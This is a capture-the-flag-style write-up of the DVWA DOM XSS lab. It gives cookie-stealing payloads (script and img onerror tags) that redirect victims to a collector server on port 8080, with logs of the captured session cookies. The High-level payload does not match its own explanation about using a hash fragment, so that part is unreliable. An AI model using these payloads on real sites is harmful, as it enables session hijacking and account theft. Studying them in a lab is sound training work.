# DVWA - XSS (DOM)

"Cross-Site Scripting (XSS)" attacks are a type of injection problem, in which malicious scripts are injected into the otherwise benign and trusted web sites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end user. Flaws that allow these attacks to succeed are quite widespread and occur anywhere a web application using input from a user in the output, without validating or encoding it. An attacker can use XSS to send a malicious script to an unsuspecting user. The end user's browser has no way to know that the script should not be trusted, and will execute the JavaScript. Because it thinks the script came from a trusted source, the malicious script can access any cookies, session tokens, or other sensitive information retained by your browser and used with that site. These scripts can even rewrite the content of the HTML page. DOM Based XSS is a special case of reflected where the JavaScript is hidden in the URL and pulled out by JavaScript in the page while it is rendering rather than being embedded in the page when it is served. This can make it stealthier than other attacks and WAFs or other protections which are reading the page body do not see any malicious content.

Objective: run JavaScript in another user's browser, use this to steal the cookie of a logged in user.

## Security Level: Low

![alt text](pics/xssD_lowSec1.png)

On submissoin of the form, we see:

```
http://localhost:4280/vulnerabilities/xss_d/?default=English
```

Whatever is being assigned to `default` is written into the web page's html. We will utilize this URL parameter as the attack vector. A simple request verifies it works: 

```
http://localhost:4280/vulnerabilities/xss_d/?default=%3Cscript%3Ealert(%22TEST%20ATTACK%20VECTOR%22)%3C/script%3E
```

![alt text](pics/xssD_lowSec2.png)

To steal the cookie, we first start a server (`python3 -m http.server 8080`) to simulate sending the cookie to us, and use social engineering to get the victim to click on the following link:

```
http://localhost:4280/vulnerabilities/xss_d/default=<script>window.location='http://127.0.0.1:8080/?cookie=' + document.cookie</script>
```

By redicrecting the user to a our server, we get a server log containing the cookie:

```
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
127.0.0.1 - - [17/Feb/2026 22:20:18] "GET /?cookie=csrftoken=njGSMqRu8rxM5ITyetlPKn0wtq4aHuLJ;%20PHPSESSID=8b4138ceda64892e0d5c06229667a18f;%20security=low HTTP/1.1" 200 -
```

## Security Level: Medium

In the URL we now see

```
http://localhost:4280/vulnerabilities/xss_d/?default=English
```

and our previous payload no longer works. In a URL, the question mark signals the end of the file path and the start of the query string (i.e. the server stops looking for files and start parsing variables). Attempting to URL encode the `+` also does not work; the web app is likely now blacklisiting anything matching `script`. We instead inject via another tag: `img`.

> additionally, analyzing the source code via Chrome Dev Tools shows that the `default` dropdown in the form is wrapped in a select statement. We escape out of it first so that the code will run.

```
http://localhost:4280/vulnerabilities/xss_d/?default=</select><img src=x onerror=window.location='http://127.0.0.1:8080/?cookie='+document.cookie>
```

The injection is successful and the code runs:

```
127.0.0.1 - - [17/Feb/2026 22:36:56] "GET /?cookie=csrftoken=njGSMqRu8rxM5ITyetlPKn0wtq4aHuLJ;%20PHPSESSID=8b4138ceda64892e0d5c06229667a18f;%20security=medium HTTP/1.1" 200 -
```

## Security Level: High

Again, the previous exploit does not work. Since we know this is DOM based XSS, the security check is probably happening on the server side. Thus, if we operate completly on the client side, we can manufacture an exploit.

In the structure of a URL, everything after a hash symbol is not sent to the server in the HTTP request. Thus, we can effectively hide our payload from the server, and the JS will execute in the browser:

```
http://localhost:4280/vulnerabilities/xss_d/?default=</select><img src=x onerror=window.location='http://127.0.0.1:8080/?cookie='+document.cookie>
```

This is successful, and we get a server log with the cookie:

```
127.0.0.1 - - [17/Feb/2026 22:48:01] "GET /?cookie=csrftoken=njGSMqRu8rxM5ITyetlPKn0wtq4aHuLJ;%20PHPSESSID=8b4138ceda64892e0d5c06229667a18f;%20security=high HTTP/1.1" 200 -
```

## Security Level: Impossible

The contents taken from the URL are encoded by default by most browsers which prevents any injected JavaScript from being executed.